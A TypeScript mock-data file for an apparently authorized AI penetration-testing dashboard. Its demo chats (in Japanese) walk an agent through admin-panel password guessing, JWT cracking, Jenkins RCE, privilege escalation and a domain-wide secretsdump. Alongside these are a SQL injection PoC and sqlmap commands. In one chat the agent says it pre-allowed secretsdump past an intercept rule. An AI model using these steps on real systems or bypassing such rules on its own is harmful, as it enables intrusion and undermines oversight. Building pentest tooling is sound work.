import type { Activity, Conversation, FindingAsset } from "../../types";
import { assetRef, assets } from "./assets";
import { T } from "./tasks";

// ── Conversations (chat) ─────────────────────────────────────────────────────
export const conversations: Conversation[] = [
  {
    id: 1,
    agent_key: "mainagent",
    title: "acme 管理画面の侵入ポイントの検討",
    llm_profile_id: 1,
    pinned: true,
    pinned_at: T("2026-07-26T04:00:00Z"),
    created_at: T("2026-07-25T10:00:00Z"),
    updated_at: T("2026-07-26T03:40:00Z"),
  },
  {
    id: 2,
    agent_key: "mainagent",
    title: "API 権限バイパスの攻撃面の整理",
    llm_profile_id: 2,
    created_at: T("2026-07-24T16:00:00Z"),
    updated_at: T("2026-07-24T17:20:00Z"),
  },
  {
    id: 3,
    agent_key: "mainagent",
    title: "内部網の横展開 · DMZ からドメインコントローラーへの攻撃経路の計画",
    llm_profile_id: 1,
    created_at: T("2026-07-25T15:45:00Z"),
    updated_at: T("2026-07-26T00:25:00Z"),
  },
];

export const conversationMessages: Record<number, Activity[]> = {
  1: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-25T10:00:00Z"),
      kind: "user",
      summary: "管理画面はどこにあって、まずどこから攻略する？",
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:04Z"),
      kind: "thinking",
      summary:
        "まず admin.example.com のログインページの技術スタックと防御手段（CAPTCHA／レート制限）を確認し、デフォルトパスワードを使うか辞書攻撃にするか決める。",
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:06Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c11",
      summary: "curl -s https://admin.example.com/login | grep -Eo 'element-ui|captcha|csrf'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:08Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c11",
      summary: "element-ui\ncsrf",
      detail: "Element-UI の管理画面で、CSRF トークンはあるが CAPTCHA はない。",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:20Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c12",
      summary:
        "for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code}\\n' -d 'username=x&password=y' https://admin.example.com/login; done",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:24Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c12",
      summary: "401\\n401\\n401\\n401\\n401",
      detail: "連続 5 回試してもロックも CAPTCHA もない → レート制限がなく、ブルートフォースが可能。",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:30Z"),
      kind: "text",
      summary:
        "結論から言うと、Element-UI の管理画面で、CAPTCHA もレート制限もありません。攻略順は ① まずデフォルトパスワード一覧（admin/admin、admin/admin123、admin/123456）を試し、② 合わなければ top1000 の辞書へ進みます。「管理画面のデフォルトパスワードテスト」を高い優先度の意図として worker エージェントへ注入してあります。",
    },
    { seq: 8, worker: "user", ts: T("2026-07-26T03:40:00Z"), kind: "user", summary: "できた？" },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-07-26T03:40:05Z"),
      kind: "text",
      summary:
        "成功しました。admin/admin123 でコンソールにすぐログインし、高リスクの脆弱性として記録しながら「管理画面の管理権限を取得」という目標の達成を証明しました。次はユーザーデータの読み取り（目標②）へ切り替えます。",
    },
  ],
  2: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-24T16:00:00Z"),
      kind: "user",
      summary: "api.example.com の権限バイパスの攻撃面を整理して。",
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:05Z"),
      kind: "thinking",
      summary: "まず API の認証方式と主要なエンドポイント数件の動作を把握し、そのあと IDOR / JWT のリスクを判断する。",
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:10Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c21",
      summary: "curl -s https://api.example.com/v1/users/me -H 'Authorization: Bearer <self>' | jq '{id,role}'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c21",
      summary: '{ "id": 42, "role": "user" }',
      detail: "一般ユーザーのトークンは有効である。",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:30Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c22",
      summary: "echo '<jwt>' | cut -d. -f1 | base64 -d; # アルゴリズムを確認",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:31Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c22",
      summary: '{"alg":"HS256","typ":"JWT"}',
      detail: "HS256 の対称署名なので、鍵が弱ければオフラインのブルートフォースで偽造できる。",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-24T16:01:00Z"),
      kind: "text",
      summary:
        "権限バイパスの攻撃面は 2 つあります。① /v1/orders?id= はオートインクリメントの数値 id なので → 典型的な IDOR であり、id を変えて他人の注文を読んでみます。② JWT は HS256 を使うため、john/hashcat で鍵を総当たりすれば → 任意の sub を偽造して権限をバイパスできます。この 2 つを意図として 1 つずつ派生させました。コストが低く影響が直接的な IDOR から先に行うことを勧めます。",
    },
  ],
  3: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-25T15:45:00Z"),
      kind: "user",
      summary: "シェルは取れた。次は内部網をどう攻略する？",
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-25T15:45:05Z"),
      kind: "thinking",
      summary:
        "www-data の権限では内部網の横展開は難しいので、まずローカルの権限昇格を見る。root を取ったあと DMZ を pivot にして、ホストの生存検知を行う。",
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-25T15:45:10Z"),
      kind: "text",
      summary:
        "最初の段階は権限昇格です。sudo -l に python3 がパスワードなしであるので、すぐに root へ上げます。そのあと DMZ を踏み台にして内部網の生存スキャン（fscan）を回し、ドメインコントローラーと CI/CD サーバーを重点的に探します。",
    },
    {
      seq: 4,
      worker: "user",
      ts: T("2026-07-25T21:05:00Z"),
      kind: "user",
      summary: "内部網で 3 台スキャンされて、Jenkins の 8080 が開いていたけど、勝ち目はある？",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:08Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c31",
      summary: "proxychains curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c31",
      summary: "200",
      detail: "/script にすぐアクセスでき、認証は不要である。",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:20Z"),
      kind: "text",
      summary:
        "勝ち目はあります。Script Console に認証がなく、そのまま Groovy RCE になります。worker がこのホストを優先して攻略するよう、ヒントを注入してあります。掌握したあとは資格情報ストアに注目すべきで、中にドメインアカウントがある可能性があります。",
    },
    {
      seq: 8,
      worker: "user",
      ts: T("2026-07-25T23:25:00Z"),
      kind: "user",
      summary:
        "ドメインアカウントは取れた。svc_deploy が Domain Admins だったけど、このままドメインコントローラーへ行く？",
    },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-07-25T23:25:10Z"),
      kind: "text",
      summary:
        "そのとおりです。svc_deploy + Domain Admins であれば、psexec で DC01 をすぐに掌握できます。確保したあと secretsdump でドメイン全体のハッシュをダンプすれば締めくくりです。secretsdump はインターセプトルールに掛かるので、あらかじめ許可してあります。",
    },
    {
      seq: 10,
      worker: "user",
      ts: T("2026-07-26T00:22:00Z"),
      kind: "user",
      summary: "目標は掌握した。攻撃チェーンを整理して。",
    },
    {
      seq: 11,
      worker: "mainagent",
      ts: T("2026-07-26T00:22:12Z"),
      kind: "text",
      summary:
        "キルチェーン全体は次のとおりです。\n1. .git の漏えい→ソースコードのホワイトボックス化+ハードコードされた資格情報\n2. shop の Fastjson RCE→DMZ のリバースシェル\n3. sudo による権限昇格→root の足がかりを確保\n4. 内部網の発見→DC01/FS01/Jenkins\n5. Jenkins の未認証→svc_deploy のドメイン資格情報をダンプ\n6. Kerberoasting→svc_sql をクラック\n7. svc_deploy∈Domain Admins→psexec で DC01→secretsdump でドメイン全体のハッシュ\n\n4 つの目標をすべて達成し、脆弱性 17 件（高 7／中 4／低 2 + 内部網の経路 8）を確認しました。",
    },
  ],
};

// ── 资产测试覆盖度（/tasks/{id}/coverage）──
export const coverage = {
  enabled: true,
  scope_rows: 4,
  denominator: 26,
  tested: 11,
  pct: 11 / 26,
  by_type: [
    { type: "subdomain", total: 6, tested: 4 },
    { type: "service", total: 9, tested: 4 },
    { type: "endpoint", total: 8, tested: 2 },
    { type: "ip", total: 3, tested: 1 },
  ],
};

// ── 资产覆盖图（/tasks/{id}/coverage-graph）──
export const coverageGraph = {
  nodes: [
    { key: "c:1", kind: "company", label: "Acme Corp", tested: false, in_scope: false, company_id: 1 },
    {
      key: "a:1",
      kind: "root_domain",
      label: "example.com",
      tested: false,
      in_scope: false,
      asset_id: 1,
      domain: "example.com",
      company_id: 1,
    },
    {
      key: "a:2",
      kind: "subdomain",
      label: "www.example.com",
      tested: true,
      in_scope: true,
      asset_id: 2,
      domain: "www.example.com",
      root_domain: "example.com",
    },
    {
      key: "a:3",
      kind: "subdomain",
      label: "api.example.com",
      tested: true,
      in_scope: true,
      asset_id: 3,
      domain: "api.example.com",
      root_domain: "example.com",
    },
    {
      key: "a:4",
      kind: "subdomain",
      label: "admin.example.com",
      tested: false,
      in_scope: true,
      asset_id: 4,
      domain: "admin.example.com",
      root_domain: "example.com",
    },
    {
      key: "a:5",
      kind: "service",
      label: "www.example.com",
      tested: true,
      in_scope: true,
      asset_id: 5,
      domain: "www.example.com",
      url: "https://www.example.com",
      port: 443,
      page_title: "Acme ホームページ",
      status_code: 200,
    },
    {
      key: "a:6",
      kind: "endpoint",
      label: "https://www.example.com/search",
      tested: true,
      in_scope: true,
      asset_id: 6,
      url: "https://www.example.com/search?q=",
      domain: "www.example.com",
    },
    {
      key: "a:7",
      kind: "service",
      label: "api.example.com",
      tested: true,
      in_scope: true,
      asset_id: 7,
      domain: "api.example.com",
      url: "https://api.example.com",
      port: 443,
      page_title: "API Gateway",
      status_code: 401,
    },
    {
      key: "a:8",
      kind: "endpoint",
      label: "https://api.example.com/v1/orders",
      tested: false,
      in_scope: true,
      asset_id: 8,
      url: "https://api.example.com/v1/orders?id=",
      domain: "api.example.com",
    },
    {
      key: "a:9",
      kind: "service",
      label: "admin.example.com",
      tested: false,
      in_scope: true,
      asset_id: 9,
      domain: "admin.example.com",
      url: "https://admin.example.com",
      port: 443,
      page_title: "管理画面ログイン",
      status_code: 200,
    },
    {
      key: "a:10",
      kind: "ip",
      label: "203.0.113.10",
      tested: true,
      in_scope: true,
      asset_id: 10,
      ip: "203.0.113.10",
      company_id: 1,
    },
  ],
  edges: [
    { src: "a:1", dst: "c:1" },
    { src: "a:2", dst: "a:1" },
    { src: "a:3", dst: "a:1" },
    { src: "a:4", dst: "a:1" },
    { src: "a:5", dst: "a:2" },
    { src: "a:6", dst: "a:5" },
    { src: "a:7", dst: "a:3" },
    { src: "a:8", dst: "a:7" },
    { src: "a:9", dst: "a:4" },
    { src: "a:10", dst: "c:1" },
  ],
};

// ── 资产在本任务关联的意图/事实/发现（/tasks/{id}/asset-refs）──
// 播报板 demo:探索节点 → 其锚定资产。真实后端读 exploration_anchors,mock 里静态给几条。
const NODE_ASSETS: Record<string, number[]> = {
  fi1: [3],
  fi2: [2, 4],
  fi3: [5],
  fiRce: [4],
  fiPriv: [19],
  fiJenkins: [21],
  i1: [2],
  i7: [4],
};

export function nodeAssetsFor(nodeId: string): FindingAsset[] {
  return (NODE_ASSETS[nodeId] ?? []).flatMap((id) => {
    const asset = assets.find((candidate) => candidate.id === id);
    return asset ? [assetRef(id)] : [];
  });
}

export function assetRefsFor(_assetId: number) {
  return {
    intents: [
      {
        id: 12,
        kind: "intent",
        state: "done",
        summary: "www.example.com の検索エンドポイントを対象にした SQL インジェクション検知",
      },
      { id: 18, kind: "intent", state: "running", summary: "api.example.com のオブジェクト権限バイパス（IDOR）列挙" },
    ],
    facts: [
      {
        id: 34,
        kind: "fact",
        state: "confirmed",
        summary: "search?q= パラメータはインジェクション可能で、エラー応答に MySQL の文法エラーが露出",
      },
    ],
    findings: [
      { id: 41, kind: "finding", state: "confirmed", summary: "[高] SQL インジェクション www.example.com/search?q=" },
    ],
  };
}

// ── 工作空间文件管理器（/workspace/*，demo：静态示例树）──
const WS_TREE: Record<string, { name: string; dir: boolean; size: number; content?: string }[]> = {
  "": [
    { name: "t-001", dir: true, size: 0 },
    { name: "transcripts", dir: true, size: 0 },
    {
      name: "notes.md",
      dir: false,
      size: 96,
      content:
        "# ワークスペースのメモ\n\n（デモ）ワークスペースのルートディレクトリにあるサンプルファイルで、オンラインで編集して保存できます。\n",
    },
  ],
  "t-001": [
    { name: "i12", dir: true, size: 0 },
    {
      name: "recon.txt",
      dir: false,
      size: 64,
      content: "example.com\nwww.example.com\napi.example.com\nadmin.example.com\n",
    },
  ],
  "t-001/i12": [
    {
      name: "exploit.py",
      dir: false,
      size: 220,
      content:
        "#!/usr/bin/env python3\n# (demo) SQLi PoC — www.example.com/search?q=\nimport requests\n\nr = requests.get('https://www.example.com/search', params={'q': \"1' OR '1'='1\"})\nprint(r.status_code, len(r.text))\n",
    },
    {
      name: "response.html",
      dir: false,
      size: 180,
      content: "<!-- （デモ）キャプチャした応答本文の断片 -->\n<html><body>MySQL error near ''1'='1'</body></html>\n",
    },
  ],
  transcripts: [
    {
      name: "exp1-worker-i12.jsonl",
      dir: false,
      size: 512,
      content: "（デモ）生の LLM 対話記録のサンプルであり、ここでは省略します。",
    },
  ],
};

const wsClean = (p: string) => p.replace(/^\/+|\/+$/g, "");

export function workspaceList(path: string) {
  const key = wsClean(path);
  const items = WS_TREE[key] ?? [];
  const now = Date.parse("2026-08-09T03:00:00Z");
  return {
    path: key,
    entries: items.map((it, i) => ({
      name: it.name,
      path: key ? `${key}/${it.name}` : it.name,
      dir: it.dir,
      size: it.size,
      mtime: now - i * 3_600_000,
    })),
  };
}

export function workspaceRead(path: string) {
  const key = wsClean(path);
  const slash = key.lastIndexOf("/");
  const parent = slash >= 0 ? key.slice(0, slash) : "";
  const name = slash >= 0 ? key.slice(slash + 1) : key;
  const f = (WS_TREE[parent] ?? []).find((x) => x.name === name && !x.dir);
  return { path: key, size: f?.size ?? 0, binary: false, content: f?.content ?? "" };
}

// ── 工具执行历史（/commands）──
export const commandRecords = [
  {
    id: 1,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s 'https://www.example.com/search?q=test'" }),
    output: "HTTP/1.1 200 OK\nContent-Length: 12034\n<html>… 検索結果ページ …</html>",
    is_error: false,
    created_at: T("2026-08-09T02:10:00Z"),
  },
  {
    id: 2,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "sqlmap -u 'https://www.example.com/search?q=1' --batch --dbs" }),
    output: "[*] available databases [2]:\n[*] acme_prod\n[*] information_schema\nback-end DBMS: MySQL >= 5.7",
    is_error: false,
    created_at: T("2026-08-09T02:12:30Z"),
  },
  {
    id: 3,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "ffuf -u https://api.example.com/FUZZ -w common.txt -mc 200,401,403" }),
    output: "v1       [Status: 200]\nhealth   [Status: 200]\norders   [Status: 401]\nadmin    [Status: 403]",
    is_error: false,
    created_at: T("2026-08-09T02:15:00Z"),
  },
  {
    id: 4,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "nmap -sV -p- 203.0.113.10" }),
    output: "PORT    STATE SERVICE VERSION\n22/tcp  open  ssh     OpenSSH 8.9\n443/tcp open  https   nginx 1.24",
    is_error: false,
    created_at: T("2026-08-09T02:18:00Z"),
  },
  {
    id: 5,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s https://admin.example.com/login --data 'user=admin&pass=admin123'" }),
    output: "curl: (28) Operation timed out after 10000 ms",
    is_error: true,
    created_at: T("2026-08-09T02:20:00Z"),
  },
];

// ── LLM 录制（/llm/records、/llm/records/{id}）──
export const llmRecords = [
  {
    id: 1,
    ts: T("2026-08-09T02:10:02Z"),
    model: "claude-opus-4-8",
    profile_name: "デフォルト",
    session_id: "exp1-worker-i12",
    task_id: "t-001",
    worker: "worker-1",
    latency_ms: 3210,
    input_tokens: 8421,
    output_tokens: 512,
    cache_read: 6000,
    cache_write: 1200,
    status: "ok",
  },
  {
    id: 2,
    ts: T("2026-08-09T02:11:40Z"),
    model: "claude-opus-4-8",
    profile_name: "デフォルト",
    session_id: "exp1-planner",
    task_id: "t-001",
    worker: "planner",
    latency_ms: 4180,
    input_tokens: 12044,
    output_tokens: 733,
    cache_read: 9000,
    cache_write: 1500,
    status: "ok",
  },
  {
    id: 3,
    ts: T("2026-08-09T02:15:20Z"),
    model: "claude-opus-4-8",
    profile_name: "デフォルト",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 2890,
    input_tokens: 7311,
    output_tokens: 421,
    cache_read: 5200,
    cache_write: 900,
    status: "ok",
  },
  {
    id: 4,
    ts: T("2026-08-09T02:16:05Z"),
    model: "claude-opus-4-8",
    profile_name: "デフォルト",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 900,
    input_tokens: 7600,
    output_tokens: 0,
    cache_read: 5200,
    cache_write: 0,
    status: "error",
    error: "429 Too Many Requests（バックオフ後に再試行）",
  },
];

// Distinct tasks with counts, derived from llmRecords above (task picker).
export function llmRecordDetail(id: number, records = llmRecords) {
  const item = records.find((r) => r.id === id) ?? records[0];
  return {
    ...item,
    request_body: JSON.stringify(
      {
        model: item.model,
        system: "你是一个授权渗透测试系统的「执行者」…（省略）",
        messages: [{ role: "user", content: "开始执行 system 提示里的这条意图：只做它、只产生事实、做完即停。" }],
        tools: ["bash", "insert_assets", "record_fact", "report_finding"],
      },
      null,
      2,
    ),
    response_body: JSON.stringify(
      {
        stop_reason: item.status === "error" ? "error" : "tool_use",
        content: [
          {
            type: "text",
            text: "search?q= に対してインジェクション検知を行い、まずエラーベースの payload で検証する。",
          },
          { type: "tool_use", name: "bash", input: { command: "curl -s 'https://www.example.com/search?q=1%27'" } },
        ],
        usage: { input_tokens: item.input_tokens, output_tokens: item.output_tokens },
      },
      null,
      2,
    ),
    // HTTP 原文：请求含被归一化视图丢弃的完整工具 schema，响应为原始 SSE 帧。
    raw_request: JSON.stringify({
      model: item.model,
      max_tokens: 8192,
      stream: true,
      system: [
        { type: "text", text: "你是一个授权渗透测试系统的「执行者」…（省略）", cache_control: { type: "ephemeral" } },
      ],
      messages: [{ role: "user", content: "开始执行 system 提示里的这条意图：只做它、只产生事实、做完即停。" }],
      tools: [
        {
          name: "bash",
          description: "在目标环境中执行一条 shell 命令并返回其输出。",
          input_schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
        },
      ],
      thinking: { type: "enabled" },
    }),
    raw_response: [
      `event: message_start`,
      `data: {"type":"message_start","message":{"id":"msg_01mock","model":"${item.model}","usage":{"input_tokens":${item.input_tokens},"output_tokens":1}}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"search?q= に対してインジェクション検知を行う。"}}`,
      ``,
      `event: content_block_start`,
      `data: {"type":"content_block_start","index":1,"content_block":{"type":"tool_use","id":"toolu_01mock","name":"bash"}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":1,"delta":{"type":"input_json_delta","partial_json":"{\\"command\\":\\"curl -s 'https://www.example.com/search?q=1%27'\\"}"}}`,
      ``,
      `event: message_delta`,
      `data: {"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":${item.output_tokens}}}`,
      ``,
      `event: message_stop`,
      `data: {"type":"message_stop"}`,
      ``,
    ].join("\n"),
  };
}
